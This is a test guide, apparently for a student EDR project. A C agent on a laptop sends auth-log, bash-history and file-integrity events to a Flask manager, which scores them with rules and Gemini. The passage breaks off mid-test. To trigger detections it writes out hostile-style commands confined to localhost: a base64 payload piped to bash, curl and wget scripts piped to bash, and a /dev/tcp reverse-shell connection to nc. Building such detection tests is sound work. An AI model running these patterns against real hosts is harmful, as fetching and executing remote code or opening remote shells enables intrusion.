# Full System Test Guide (A to Z) — Laptop-as-Endpoint Edition

A complete, deeply explained walkthrough for testing every part of the
system using **this laptop as the real endpoint** the agent monitors -
not a throwaway `/tmp` file. It covers manager setup, agent setup,
manager-only test cases, agent-only test cases, real attack scenarios
(every one genuinely real and captured automatically - explained
below), AI analysis, alerting, the dashboard, and the automated test
suites. Part 6 gives at least 5 real, verified test cases for each
threat level (low/medium/high/critical).

For the fully automated, no-hands version of the same idea, see
`tests/integration/run_integration_tests.py` (results in
`docs/results.md`). This guide is for understanding *and* manually
verifying every layer yourself.

## Table of contents
- [Part 0 — How the system fits together](#part-0)
- [Part 1 — Prerequisites and permissions](#part-1)
- [Part 2 — Manager setup, explained line by line](#part-2)
- [Part 3 — Manager-only test cases (no agent needed)](#part-3)
- [Part 4 — Agent setup on this laptop](#part-4)
- [Part 5 — Agent-only test cases](#part-5)
- [Part 6 — Real end-to-end attack scenarios](#part-6)
- [Part 7 — AI analysis deep dive](#part-7)
- [Part 8 — Alerting deep dive](#part-8)
- [Part 9 — Dashboard walkthrough](#part-9)
- [Part 10 — Automated regression suites](#part-10)
- [Part 11 — Going further (optional)](#part-11)
- [Part 12 — Cleanup](#part-12)
- [Quick reference](#quick-reference)
- [Troubleshooting](#troubleshooting)

---

<a id="part-0"></a>
## Part 0 — How the system fits together

Before testing, it helps to know exactly what each piece does and how
data flows between them, since several test cases below only make
sense once you can picture this:

```
[this laptop, all real, nothing fabricated]

 tailed (new lines forwarded as they're appended):
   /var/log/auth.log, /var/log/syslog,
   ~/.bash_history (flushed immediately by PROMPT_COMMAND="history -a")
        |
        | inotify
        v
 watched directly (the agent itself detects + reports modification,
 no log file involved at all):
   /etc/passwd, /etc/hosts, /etc/crontab, /etc/ssh/sshd_config
        |
        | inotify
        v
   +-------------+        TCP/JSON         +-----------------------+
   |  edr-agent  | ----------------------> |   manager (Flask)     |
   +-------------+                         |   ingestion_service   |
                                            +-----------------------+
                                                       |
                                                       v
                                      rule engine (always runs first;
                                      regex + time-window rules)
                                                       |
                                  suspicious? --no--> AnalysisResult(threat_level="none")
                                                       |
                                                      yes
                                                       v
                                   Gemini AI (batch of recent
                                   related events, for context) --fails/no key--> fall back
                                                       |                          to rule verdict
                                                       v
                                   AnalysisResult (threat_level,
                                   confidence_score, summary,
                                   recommended_action)
                                                       |
                              threat_level >= ALERT_MIN_THREAT_LEVEL?
                                                       |
                                                      yes
                                                       v
                                   alert_service -> email (console-logged
                                   or real SMTP) -> Alert row
                                                       |
                                                       v
                              dashboard APIs (/api/*) <-- you query these
                                                       |
                                                       v
                                   /dashboard (HTML/CSS/JS) <-- you look at this
```

**Every single event gets exactly one `AnalysisResult` row** - benign
events get `threat_level: "none"` with no AI call (keeps cost/noise
down); only events the rule engine flags as suspicious get sent to
Gemini, and only events whose *final* threat level (AI-refined or
rule-based fallback) meets `ALERT_MIN_THREAT_LEVEL` produce an `Alert`.

### The agent-manager protocol
The agent sends one JSON object per line, newline-terminated, over a
plain TCP socket (`docs/protocol.md` has the full spec). Required
fields: `agent_id`, `hostname`, `log_source`, `timestamp`, `message`.
Optional: `ip_address`, `process_name`, `pid`, `severity_hint`. The
manager replies with one JSON line per event:
`{"status": "ok", "event_id": "..."}` or
`{"status": "error", "reason": "..."}`.

### Why `log_source` matters so much
The manager classifies every event into an `event_type` by looking up
the **exact** `log_source` string against a table
(`config.DEFAULT_LOG_SOURCE_EVENT_TYPES`):

| `log_source` (exact string) | `event_type` | Rules that can fire |
|---|---|---|
| `/var/log/auth.log` | `auth` | `ssh_bruteforce`, `sudo_failure` |
| `/var/log/secure` | `auth` | `ssh_bruteforce`, `sudo_failure` |
| `/var/log/syslog` | `system` | none |
| `/var/log/messages` | `system` | none |
| `shell_history` | `shell_command` | `suspicious_command` |
| `file_integrity` | `file_integrity` | `critical_file_modification` |
| `/home/<you>/.bash_history` (via `LOG_SOURCE_EVENT_TYPE_OVERRIDES`) | `shell_command` | `suspicious_command` |

Anything else defaults to `event_type: "generic"`, which no rule
matches (you can add custom mappings via `LOG_SOURCE_EVENT_TYPE_OVERRIDES`
in `.env`, covered in Part 2). **This is exactly why `log_sources` in
the agent's config must match these strings precisely** - get it
wrong and events still arrive and store fine, just with no
classification.

### How `suspicious_command` and `critical_file_modification` get real, native data
`ssh_bruteforce` and `sudo_failure` read **`/var/log/auth.log`**, a
real file your laptop already writes to via PAM/sshd - no setup needed.
`suspicious_command` and `critical_file_modification` need the same
thing - real, continuously-updated, OS-level data - and now get it two
different ways, both built directly into the agent/OS rather than
fabricated:

- **Shell commands**: bash already maintains a real command history
  file (`~/.bash_history`); the only gap is that bash only flushes it
  to disk when a shell exits, not after every command. Adding
  `PROMPT_COMMAND="history -a"` to `~/.bashrc` - a single, standard,
  documented bash feature, not a custom hook - makes bash flush every
  command immediately. The agent then just tails `~/.bash_history` like
  any other log file, using the exact same already-tested log-watcher
  code path as `/var/log/auth.log`. Once this is set up (Part 4), you
  just type real commands in any terminal, forever - nothing else to
  remember. (One real-world caveat worth knowing before your demo:
  several terminals sharing the same `~/.bash_history` can occasionally
  cause a burst of already-seen commands to be re-reported, since
  bash itself - not the agent - rewrites that file on every shell exit;
  `agent/README.md` explains why, and Part 4 recommends a single active
  terminal for a clean demo.)
- **File integrity**: the agent has a second, native watch mode -
  `log_watcher_watch_critical_files()` in `agent/src/log_watcher.c` -
  that uses `inotify`'s `IN_MODIFY|IN_ATTRIB` directly on specific
  files (not log-tailing), and synthesizes the report itself
  (`"<path> has been modified..."`, tagged `log_source: "file_integrity"`)
  the moment a real change is detected. No file, script, or manual step
  is involved at all.

**Why `/etc/shadow` and `/etc/sudoers` aren't watched by default:**
this agent runs as a normal, unprivileged user by design (the same
reason it needs `adm` group membership, not root, for
`/var/log/auth.log`) - and a normal user gets `EACCES` just trying to
`inotify_add_watch` either file (verified live: mode `640`/`440`,
root/`shadow`-group only). This is a real, deliberate least-privilege
tradeoff worth stating plainly in a defense, not a gap to apologize
for: every real EDR agent's visibility is bounded by the privilege of
the account it runs under. This project demonstrates real-time
coverage of the 4 critical files an unprivileged agent *can* see
(`/etc/passwd`, `/etc/hosts`, `/etc/crontab`, `/etc/ssh/sshd_config` -
in practice the most commonly attacked of the six) and correctly
enforces denial on the 2 that need root. A deployment that needed
shadow/sudoers coverage would run the agent (or a small additional
privileged helper) under a service account granted exactly that extra
access - a tradeoff to size deliberately for a deployment, not a
missing feature.

---

<a id="part-1"></a>
## Part 1 — Prerequisites and permissions

Check these once, up front, so nothing below surprises you.

```bash
# Build tools
gcc --version && make --version && python3 --version

# Can your user read the real auth log? (needed for Part 6's real SSH/sudo tests)
groups | grep -o adm && echo "OK: in adm group, can read /var/log/auth.log"
ls -la /var/log/auth.log
```
Expected: your user (`whoami`) should be in the `adm` group. That
group has **read** access to `/var/log/auth.log` (owned by
`syslog:adm`, mode `640`) - which is all the agent needs, since it
only ever reads. You do **not** need root/sudo to run the agent
itself against this file.

```bash
# Is sshd installed/running? (only needed if you want REAL SSH
# brute-force attempts in Part 6 - optional, sudo-based testing
# below doesn't need this at all)
systemctl is-active ssh 2>/dev/null || echo "ssh service not running/installed"
```
If it says not running, that's fine - Part 6 has a fully real
sudo-based test path that needs no extra installs, plus an optional
SSH path if you want to install `openssh-server`.

If your user is **not** in `adm`:
```bash
sudo usermod -aG adm $(whoami)
# then log out and back in (group membership is read at login)
```

---

<a id="part-2"></a>
## Part 2 — Manager setup, explained line by line

```bash
cd "manager"
python3 -m venv .venv          # skip if .venv already exists
source .venv/bin/activate
pip install -r requirements.txt
cp .env.example .env           # skip if .env already exists
```

Open `.env` and understand what each variable controls:

| Variable | What it controls | Safe default for testing |
|---|---|---|
| `DATABASE_URL` | Where SQLite stores everything | `sqlite:///manager.db` |
| `HOST` / `PORT` | Where the HTTP/dashboard API listens | `0.0.0.0` / `5000` |
| `TCP_HOST` / `TCP_PORT` | Where the agent's TCP receiver listens | `0.0.0.0` / `9000` |
| `ALLOWED_LOG_SOURCES` | Which `log_source` strings the manager will accept at all (anything else is rejected as a protocol error) | leave default - it already includes `/var/log/auth.log` |
| `LOG_SOURCE_EVENT_TYPE_OVERRIDES` | Extra `path:event_type` pairs merged on top of the built-in classification table, comma-separated (e.g. `/tmp/x.log:auth`) | leave empty unless you add a custom log path |
| `GEMINI_API_KEY` | Enables real AI analysis when set; rule-based-only fallback when empty | your real key, or empty to test the fallback path deliberately |
| `GEMINI_MODEL` | Which Gemini model to call | `gemini-2.5-flash` (confirmed working; `gemini-2.0-flash` hit a 429 quota error on the free tier during development, `gemini-1.5-flash` 404'd) |
| `ALERT_MODE` | `console` logs the alert email instead of sending it (no credentials needed); `smtp` sends a real email | `console` while iterating through test cases, `smtp` to verify real delivery once |
| `ALERT_MIN_THREAT_LEVEL` | Minimum `threat_level` that produces an `Alert` (`low` < `medium` < `high` < `critical`) | `high` |
| `ALERT_RECIPIENTS` | Comma-separated email addresses | your real inbox |
| `SMTP_*` | Real SMTP credentials, only used when `ALERT_MODE=smtp`. With Gmail you need an [App Password](https://myaccount.google.com/apppasswords) (requires 2-Step Verification) - your normal Gmail password will not work | your real values |

Apply migrations and start the manager:
```bash
export FLASK_APP=run.py
flask db upgrade
python run.py
```
Leave this running in its own terminal for the rest of the guide.

**Verify:**
```bash
curl -s http://localhost:5000/health
```
```json
{"status": "ok", "service": "central-manager", "database": "ok", "timestamp": "..."}
```
If `database` isn't `"ok"`, re-run `flask db upgrade`. If the command
hangs or refuses to connect, check nothing else is already using port
5000 or 9000 (`ss -ltn | grep -E ':5000|:9000'`).

---

<a id="part-3"></a>
## Part 3 — Manager-only test cases (no agent needed)

These exercise the manager in isolation, sending raw TCP/JSON exactly
like an agent would but without building one - useful for confirming
the manager itself is sound before adding the agent into the mix.

### TC-M1: Health and database connectivity
```bash
curl -s http://localhost:5000/health
```
**Pass:** `status: "ok"`, `database: "ok"`.

### TC-M2: Protocol validation rejects malformed input
```bash
python3 - <<'EOF'
import json, socket
payload = {"agent_id": "test", "hostname": "h"}  # missing required fields
with socket.create_connection(("127.0.0.1", 9000), timeout=3) as s:
    s.sendall((json.dumps(payload) + "\n").encode())
    print(s.recv(4096).decode())
EOF
```
**Pass:** `{"status": "error", "reason": "..."}` mentioning the
missing field(s). This proves the TCP receiver validates strictly,
which matters since it's a machine-to-machine protocol where silently
accepting garbage would corrupt the database.

### TC-M3: Protocol validation rejects a disallowed `log_source`
```bash
python3 - <<'EOF'
import json, socket
payload = {"agent_id": "test", "hostname": "h", "log_source": "/etc/random/path",
           "timestamp": "2026-06-20T10:00:00Z", "message": "x"}
with socket.create_connection(("127.0.0.1", 9000), timeout=3) as s:
    s.sendall((json.dumps(payload) + "\n").encode())
    print(s.recv(4096).decode())
EOF
```
**Pass:** error response - `/etc/random/path` isn't in
`ALLOWED_LOG_SOURCES`.

### TC-M4: A valid event is accepted and classified
```bash
python3 - <<'EOF'
import json, socket
payload = {"agent_id": "tc-m4", "hostname": "test-host", "log_source": "/var/log/auth.log",
           "timestamp": "2026-06-20T10:00:00Z", "message": "harmless log line"}
with socket.create_connection(("127.0.0.1", 9000), timeout=3) as s:
    s.sendall((json.dumps(payload) + "\n").encode())
    print(s.recv(4096).decode())
EOF
curl -s "http://localhost:5000/api/events?agent_id=tc-m4&include_analysis=true" | python3 -m json.tool
```
**Pass:** `{"status": "ok", "event_id": "..."}`, then the event shows
`event_type: "auth"` and `analysis.threat_level: "none"`.

### TC-M5: Agent upsert and `last_seen`/`status`
```bash
curl -s "http://localhost:5000/api/agents?status=online" | python3 -c "
import json,sys
d=json.load(sys.stdin)
print([a['agent_id'] for a in d['agents']])
"
```
**Pass:** `tc-m4` appears, confirming the manager auto-registers
agents on first contact (no separate "register" step in the protocol).

### TC-M6: Pagination clamps instead of erroring
```bash
curl -s "http://localhost:5000/api/events?limit=99999&offset=-5"
```
**Pass:** `200 OK`, with `limit`/`offset` silently clamped to valid
bounds (default max `200`) rather than a `400` - the dashboard APIs
are designed to tolerate a human typo in the URL bar; the strict TCP
protocol (TC-M2/M3) is the layer that rejects bad input loudly.

### TC-M7: Filtering by `threat_level`, `event_type`, `agent_id`
```bash
curl -s "http://localhost:5000/api/events?event_type=auth&limit=5"
curl -s "http://localhost:5000/api/analysis?threat_detected=true&limit=5"
curl -s "http://localhost:5000/api/alerts?status=sent&limit=5"
```
**Pass:** each returns only matching rows; `total` reflects the
filtered count, not the grand total.

### TC-M8: Same-timestamp events still order deterministically
This guards against a real bug Milestone 9 caught - see
`docs/defense-notes.md`'s "same-second event ordering" entry. Two
events with an identical `created_at` must still come back
newest-inserted-first:
```bash
cd "../manager" && .venv/bin/python -m pytest tests/test_api_events.py::test_list_events_breaks_created_at_ties_by_id -v
```
**Pass:** `PASSED`.

---

<a id="part-4"></a>
## Part 4 — Agent setup on this laptop

```bash
cd "agent"
make
make test    # unit tests - JSON encoder, config loader, log watcher rotation handling
```
**Pass:** clean build (zero warnings), three `all tests passed` lines.

**One-time real-capture setup**, before configuring the agent itself:
add this to `~/.bashrc` (the user's real shell config, not anything
project-specific) so bash flushes every real command to your real
`~/.bash_history` immediately, instead of only at shell exit:
```bash
# in ~/.bashrc:
PROMPT_COMMAND="history -a${PROMPT_COMMAND:+; $PROMPT_COMMAND}"
```
Open a **brand-new terminal** (or `source ~/.bashrc`) and confirm it
took effect:
```bash
echo $PROMPT_COMMAND
```
**Pass:** includes `history -a` somewhere in the output.

Then, since the manager only accepts `log_source` values in its
allow-list (Part 0), add your real `~/.bash_history` path to
`manager/.env` (substitute your own home directory):
```bash
# in manager/.env:
ALLOWED_LOG_SOURCES=/var/log/auth.log,/var/log/secure,/var/log/syslog,/var/log/messages,shell_history,file_integrity,/home/<you>/.bash_history
LOG_SOURCE_EVENT_TYPE_OVERRIDES=/home/<you>/.bash_history:shell_command
```
`ALLOWED_LOG_SOURCES` **replaces** the built-in default list when set,
so list all the originals plus your new path, not just the new one.
Restart the manager after this change.

Now configure the agent for this real laptop:
```bash
cp config/agent.conf.example config/agent.conf
```
Edit `config/agent.conf` (substitute your own home directory and the
critical files you want watched):
```
agent_id=laptop-001
manager_host=127.0.0.1
manager_port=9000
log_sources=/var/log/auth.log,/home/<you>/.bash_history,shell_history,file_integrity
critical_files=/etc/passwd,/etc/hosts,/etc/crontab,/etc/ssh/sshd_config
reconnect_initial_delay_seconds=1
reconnect_max_delay_seconds=30
```
`/var/log/auth.log` needs no `.env` change - it's already a
default-recognized source. `critical_files` is the agent's native,
real-time file-integrity watch (Part 0) - not a log path, and not
listed in `log_sources`; it doesn't need an `ALLOWED_LOG_SOURCES` entry
either, since the agent synthesizes its own `file_integrity`-tagged
events rather than forwarding a real log line from one of these paths.
The bare `shell_history`/`file_integrity` entries are only kept for
Part 5's agent-mechanics tests (plain throwaway scratch files) - Part 6
onward never touches them, using your real `~/.bash_history` and the
native `critical_files` watch exclusively.

```bash
./build/edr-agent config/agent.conf
```
**Pass:**
```
agent: connected to 127.0.0.1:9000
agent: laptop-001 monitoring 4 log source(s), forwarding to 127.0.0.1:9000
agent: real-time file-integrity watch active on 4 of 4 configured critical file(s)
```
Leave this running in its own terminal (the same one you confirmed
`PROMPT_COMMAND` in, or any other - the agent process itself doesn't
care about your shell's `PROMPT_COMMAND`, only *your* terminal typing
test commands later does) for the rest of the guide.

**Before running Part 6, close any other terminals/IDE panes you have
open.** `~/.bash_history` is a file bash itself rewrites (trimmed to
`HISTFILESIZE` lines) every time *any* shell using it exits; with
several shells open at once, one's exit can occasionally clobber lines
another just wrote, which can surface as a burst of already-seen
commands being reported again (see `agent/README.md`'s note on this).
With a single active terminal - the realistic setup for a live
demo - this doesn't happen.

If you see `log_watcher: cannot open /var/log/auth.log`, your user
isn't in the `adm` group - revisit Part 1. If the critical-file count
shows fewer than configured, check the manager's/agent's stderr for
`cannot watch critical file <path>` - expected and correct for
`/etc/shadow`/`/etc/sudoers` if you added either (see Part 0).

---

<a id="part-5"></a>
## Part 5 — Agent-only test cases

These confirm the agent's own behavior, independent of which rule
ends up matching - useful for isolating "is this an agent problem or
a manager problem" when something doesn't classify as expected. They
intentionally use plain throwaway scratch files (`shell_history`,
`file_integrity` as bare relative filenames, still allowed by the
manager's default `ALLOWED_LOG_SOURCES`) rather than your real
`~/.bash_history`/critical files from Part 4 onward - these tests are
about the log-watcher's *mechanics* (rotation, multi-source isolation,
reconnect), not about real attack scenarios, so a disposable scratch
file is the right tool here; Part 6 onward switches to exclusively real
data for that reason.

### TC-A1: Agent never replays log history
Before starting the agent, a log file already has old content; after
starting, only newly appended lines should be forwarded.
```bash
# with the agent stopped:
echo "old line from before the agent started" >> shell_history
./build/edr-agent config/agent.conf &
sleep 1
curl -s "http://localhost:5000/api/events?agent_id=laptop-001" | python3 -c "import json,sys; print(json.load(sys.stdin)['total'])"
```
**Pass:** `0` - the pre-existing line was never sent. (Already proven
in `agent/tests/test_log_watcher.c`; this just confirms it live.)

### TC-A2: Multiple log sources tracked independently
```bash
echo "line in shell_history" >> shell_history
echo "line in file_integrity" >> file_integrity
sleep 1
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&limit=2" | python3 -c "
import json,sys
d=json.load(sys.stdin)
for e in d['events']: print(e['parsed_message']['log_source'], '->', e['raw_message'])
"
```
**Pass:** both lines arrive, each correctly tagged with its own
`log_source` - confirms the agent's per-source offset tracking doesn't
cross-contaminate between files.

### TC-A3: Special characters survive the wire round-trip
```bash
printf 'line with a "quote" and a back\\slash\n' >> shell_history
sleep 1
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&limit=1" | python3 -c "
import json,sys
print(json.load(sys.stdin)['events'][0]['raw_message'])
"
```
**Pass:** the exact original text comes back unescaped, confirming
the agent's hand-rolled JSON encoder (`agent/src/json_writer.c`)
escapes correctly and the manager decodes correctly.

### TC-A4: Log rotation (copytruncate-style)
```bash
echo "content before rotation" > shell_history
sleep 0.5
# simulate logrotate's copytruncate: truncate the file out from under the agent
: > shell_history
echo "content after rotation" >> shell_history
sleep 1
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&limit=1" | python3 -c "
import json,sys
print(json.load(sys.stdin)['events'][0]['raw_message'])
"
```
**Pass:** `content after rotation` - the agent detected the file
shrank below its last-read offset and reopened from byte 0, instead
of either crashing or getting stuck. (Real logrotate on this laptop
runs daily via `/etc/cron.daily/logrotate` - you don't need to wait
for that; this manually reproduces the same condition.)

### TC-A5: Reconnect after a manager outage
```bash
# in the manager's terminal: Ctrl+C
echo "sent while manager is down" >> shell_history
# watch the agent's terminal:
#   agent: send failed, connection lost
#   agent: will retry connecting in 1s
#   agent: will retry connecting in 2s ...
# restart the manager: python run.py (same terminal as before)
sleep 9
echo "sent after manager recovery" >> shell_history
sleep 1
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&limit=5" | python3 -c "
import json,sys
d=json.load(sys.stdin)
msgs=[e['raw_message'] for e in d['events']]
print('dropped line present:', 'sent while manager is down' in msgs, '(expect False)')
print('recovery line present:', 'sent after manager recovery' in msgs, '(expect True)')
"
```
**Pass:** dropped line absent, recovery line present, agent's terminal
shows `agent: connected to 127.0.0.1:9000` reappearing on its own -
**no agent restart needed**. This is best-effort delivery by design:
lines sent while disconnected are gone for good, not queued (see
`agent/README.md`'s "what's deliberately out of scope").

---

<a id="part-6"></a>
## Part 6 — Real end-to-end attack scenarios

Every scenario in this Part is **genuinely real activity, captured
automatically** - no wrapper script, no `echo "..." >> shell_history`,
no manual log line anywhere below. The SSH/sudo scenarios generate
genuine entries written by your laptop's own PAM/sshd into the real
`/var/log/auth.log`. The shell-command scenarios come from your real
`~/.bash_history`, flushed live by `PROMPT_COMMAND="history -a"` (Part
4). The file-integrity scenario comes from the agent's own native
`inotify` watch on real critical files (Part 0) - nothing to set up in
this Part at all. TC-6.5–TC-6.8 below give you **5 real, verified test
cases for each threat level** - medium, high, critical, and low - for
your project defense.

**One real-world consequence of wiring in your genuinely live
`~/.bash_history`**: if you have other terminals open and typing
during a test (totally normal daily use, or just this guide's own
`curl`/`sleep` commands counting as real commands too), those also
become real `shell_command` events. The `event_type=...` filters used
throughout this Part keep each check looking at the right *category*
of event; they don't guarantee a given check is looking at *your* most
recent one specifically if something else genuinely happened in the
same second. For a live defense, the practical fix is the obvious one:
don't run unrelated commands in other terminals mid-test.

**Important timing note, applies to every check below that follows a
*suspicious* (non-benign) real action:** the manager doesn't store an
event and reply to the agent until it's *fully* processed - rule engine,
then a real Gemini AI call (only for events the rule engine flags as
suspicious; benign events skip this and resolve instantly). We measured
this AI round trip at ~10 seconds for a single event, and the manager's
own logs have shown it occasionally taking 30-60+ seconds during a
Gemini rate-limit retry (visible as `429 RESOURCE_EXHAUSTED` in the
manager's terminal). So every code block below that checks the result
of a suspicious action uses `sleep 15`, not the `sleep 1` you'll see in
Part 5's benign-only checks. **If 15s still shows an older/unrelated
event** (most likely during a rate-limit retry), that's not a failure -
just wait a few more seconds and re-run the same `curl` command.

### TC-6.1: Benign baseline
Just let the system run for a minute - any normal `sudo` you run
correctly, or any ordinary real command you type (`ls`, `cd`, `git
status`, ...), lands as `event_type: "shell_command"` or `"auth"` with
`threat_level: "none"` - none of `suspicious_command.py`'s patterns
match, so it's stored with zero AI calls, exactly like any other
benign event.
```bash
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&limit=1&include_analysis=true" | python3 -m json.tool
```
**Pass:** `threat_level: "none"`.

### TC-6.2: Real failed sudo attempt (genuinely real, no setup needed)
In **your own terminal** (this needs an interactive password prompt,
so run it yourself, not via a script):
```bash
sudo -k                 # forget cached sudo credentials so this actually prompts
sudo whoami
```
Type a **wrong** password at the prompt (or just press Enter on an
empty one) - PAM logs `"sudo: ... incorrect password attempt"` or
`"... authentication failure"` to `/var/log/auth.log` using its own
system privileges; you don't need root to *cause* this entry, only
the OS needs root to *write* it, which it already has.
```bash
sleep 15
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&include_analysis=true&limit=1" | python3 -m json.tool
```
**Pass:** `event_type: "auth"`, `analysis.threat_level: "medium"`,
summary `"[sudo_failure] Failed sudo authentication attempt"`.

Repeat the wrong-password attempt **two more times** (3 total within
5 minutes), waiting `sleep 15` before each check as above:
**Pass on the 3rd:** `threat_level: "high"`, summary mentions `"3
failed sudo attempts ... within 5 minutes"` - this is
`sudo_failure.py`'s `REPEAT_THRESHOLD = 3`.

Then run a real, correct `sudo` command:
```bash
sudo whoami
```
**Pass:** `threat_level: "none"` - confirms the rules are precise
about *which* failure/success type they react to.

This wasn't always true: testing this exact sequence against this
laptop's real `auth.log` originally caught a real bug. `sudo`'s
success line goes through PAM's generic session module:
`pam_unix(sudo:session): session opened for user root(uid=0) by ...`,
and `ssh_bruteforce.py`'s old `SUCCESS_PATTERN` included the generic
phrase `"session opened for user"` - intended to catch SSH login
sessions, but that exact phrase is written by **any** PAM session
(cron, su, sudo, sshd alike), not SSH specifically. With 3+ recent
sudo failures already in the window, a real successful `sudo` would
satisfy `_check_success_after_failures`'s threshold and incorrectly
escalate to `"critical"` ("possible compromised credential") - a false
positive a throwaway `/tmp` test file never exposed, since nothing
else writes that phrase into a file you control by hand. Fixed by
narrowing `SUCCESS_PATTERN` to sshd's actual `"Accepted
password|publickey|keyboard-interactive"` log line, which also fixed a
pre-existing gap where key-based SSH logins (`"Accepted publickey"`)
were never matched at all. See `docs/defense-notes.md` for the full
writeup; covered by `test_unrelated_pam_session_message_does_not_trigger`
and `test_accepted_publickey_after_failures_is_critical` in
`manager/tests/test_rules_ssh_bruteforce.py`.

### TC-6.3 (optional): Real SSH brute force
This needs `sshd` installed and running - it's optional because
enabling a network-listening service, even bound to localhost, is a
real system change you should decide on deliberately, not something
to do just to pass a test case.
```bash
sudo apt install openssh-server
sudo systemctl enable --now ssh
```
Now generate 5 real failed attempts against your own machine:
```bash
for i in 1 2 3 4 5; do
  ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no \
      definitely-not-a-real-user@localhost echo test 2>/dev/null
done
```
(This will prompt for a password each time - just press Enter or type
anything; the login fails either way since the user doesn't exist,
and PAM logs a real `"Failed password"` line to `/var/log/auth.log`.)
```bash
sleep 15
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&include_analysis=true&limit=1" | python3 -m json.tool
```
**Pass:** on the 5th, `threat_level: "high"` (or AI-refined, see Part
7), summary mentions `ssh_bruteforce`.

Now log in for real with a valid account:
```bash
ssh your-real-username@localhost echo test
```
**Pass:** `threat_level: "critical"` - `ssh_bruteforce.py`'s
"successful login after recent failures - possible compromised
credential" escalation, `ESCALATION_FAILURE_THRESHOLD = 3`.

**Cleanup this optional step** when done (Part 12 has the full list):
```bash
sudo systemctl disable --now ssh
```

### TC-6.4: Confirming real-time capture is active

Everything below this point is just you typing real commands and
editing real files normally - no wrapper script, no manual log line,
nothing to remember per test case. This one check confirms the Part 4
setup actually took effect before you rely on it:

```bash
echo $PROMPT_COMMAND
```
**Pass:** includes `history -a`. If empty, this terminal predates the
`~/.bashrc` edit - open a new one, or run `source ~/.bashrc`.

```bash
echo edr-setup-check
tail -1 ~/.bash_history
```
**Pass:** the last line is `echo edr-setup-check` - the real command
you just typed was flushed to your real history file immediately, with
nothing extra run, nothing manually appended.

There's no equivalent check needed for file integrity - the agent's
native watch (Part 0, Part 4) has been running since you started it;
TC-6.7 item 5 below exercises it directly.

---

### TC-6.5: MEDIUM — 5 real, easy test cases

1. **(see TC-6.2)** Your first real failed `sudo` attempt above -
   `threat_level: "medium"`.
2. **(see TC-6.2)** Your second real failed `sudo` attempt - still
   `"medium"` (count hasn't reached `REPEAT_THRESHOLD = 3` yet).
3. Really make a real, pre-existing project file executable:
   ```bash
   chmod +x ../testcases/deploy.sh
   ```
4. Same for a second real ops-style script:
   ```bash
   chmod +x ../testcases/healthcheck.sh
   ```
5. And a third:
   ```bash
   chmod +x ../testcases/backup.sh
   ```
   After each of 3-5 (the `event_type` filter keeps this deterministic
   even on a busy real laptop, where your own ordinary typing is
   constantly producing other harmless `shell_command` events too):
   ```bash
   sleep 15
   curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=shell_command&include_analysis=true&limit=1" | python3 -m json.tool
   ```
   **Pass (each):** `threat_level: "medium"`, summary mentions `"File
   made executable"`.

---

### TC-6.6: HIGH — 5 real, easy test cases

1. **(see TC-6.2)** Your third real failed `sudo` attempt within 5
   minutes - escalates to `threat_level: "high"`.
2. A real, complete (if you want, throwaway) account creation:
   ```bash
   sudo useradd -m edr_demo_user1
   sleep 15
   curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=shell_command&include_analysis=true&limit=1" | python3 -m json.tool
   sudo userdel -r edr_demo_user1   # clean up right away
   ```
   **Pass:** `threat_level: "high"`, summary mentions `"Unauthorized
   user account creation"`.
3. The same rule, a different real tool (`adduser` instead of
   `useradd` - both are genuinely common, both matched):
   ```bash
   sudo adduser --disabled-password --gecos "" edr_demo_user2
   sleep 15
   curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=shell_command&include_analysis=true&limit=1" | python3 -m json.tool
   sudo deluser edr_demo_user2
   ```
   **Pass:** `threat_level: "high"`, same summary.
4. A real base64-decoded payload, genuinely decoded and genuinely
   executed (this one is intentionally harmless - it just prints text -
   so it's safe to really run; the rule only looks at the command text,
   not what it does):
   ```bash
   echo ZWNobyBkZW1vLXBheWxvYWQtZXhlY3V0ZWQ= | base64 -d | bash
   sleep 15
   curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=shell_command&include_analysis=true&limit=1" | python3 -m json.tool
   ```
   **Pass:** prints `demo-payload-executed` to your terminal (genuinely
   ran), and `threat_level: "high"`, summary mentions `"Base64-decoded
   payload piped to a shell"`.
5. **(see TC-6.3)** 5 real failed SSH logins against your own real
   `sshd` - escalates to `threat_level: "high"` on the 5th.

---

### TC-6.7: CRITICAL — 5 real, easy test cases

1. **(see TC-6.3)** A real successful SSH login right after 3+ real
   recent failures - `threat_level: "critical"`.
2. A real download-and-execute, safely contained to your own machine -
   spin up a real local HTTP server serving one real harmless script,
   then really fetch-and-run it:
   ```bash
   mkdir -p /tmp/edr_demo_http && echo 'echo "hello from a real downloaded script"' > /tmp/edr_demo_http/hello.sh
   (cd /tmp/edr_demo_http && python3 -m http.server 8099 >/dev/null 2>&1 &)
   sleep 1
   curl -s http://127.0.0.1:8099/hello.sh | bash
   sleep 15
   curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=shell_command&include_analysis=true&limit=1" | python3 -m json.tool
   pkill -f "http.server 8099"
   ```
   **Pass:** prints `hello from a real downloaded script` (genuinely
   fetched and run), and `threat_level: "critical"`, summary mentions
   `"Remote script download piped directly to a shell"`.
3. Same rule, the `wget` variant - genuinely different real tool, same
   real local server:
   ```bash
   (cd /tmp/edr_demo_http && python3 -m http.server 8098 >/dev/null 2>&1 &)
   sleep 1
   wget -qO- http://127.0.0.1:8098/hello.sh | bash
   sleep 15
   curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=shell_command&include_analysis=true&limit=1" | python3 -m json.tool
   pkill -f "http.server 8098"
   ```
   **Pass:** same as above.
4. A genuinely working reverse shell, safely contained to `localhost`
   (a real listener you control, on your own machine - nothing leaves
   your laptop):
   ```bash
   nc -l 4444 -q 2 > /tmp/edr_demo_nc.log 2>&1 &
   sleep 1
   timeout 3 bash -c 'exec 3<>/dev/tcp/127.0.0.1/4444; echo connected-for-real >&3'
   sleep 15
   curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=shell_command&include_analysis=true&limit=1" | python3 -m json.tool
   cat /tmp/edr_demo_nc.log   # shows "connected-for-real" - the connection genuinely worked
   ```
   **Pass:** `threat_level: "critical"`, summary mentions `"Possible
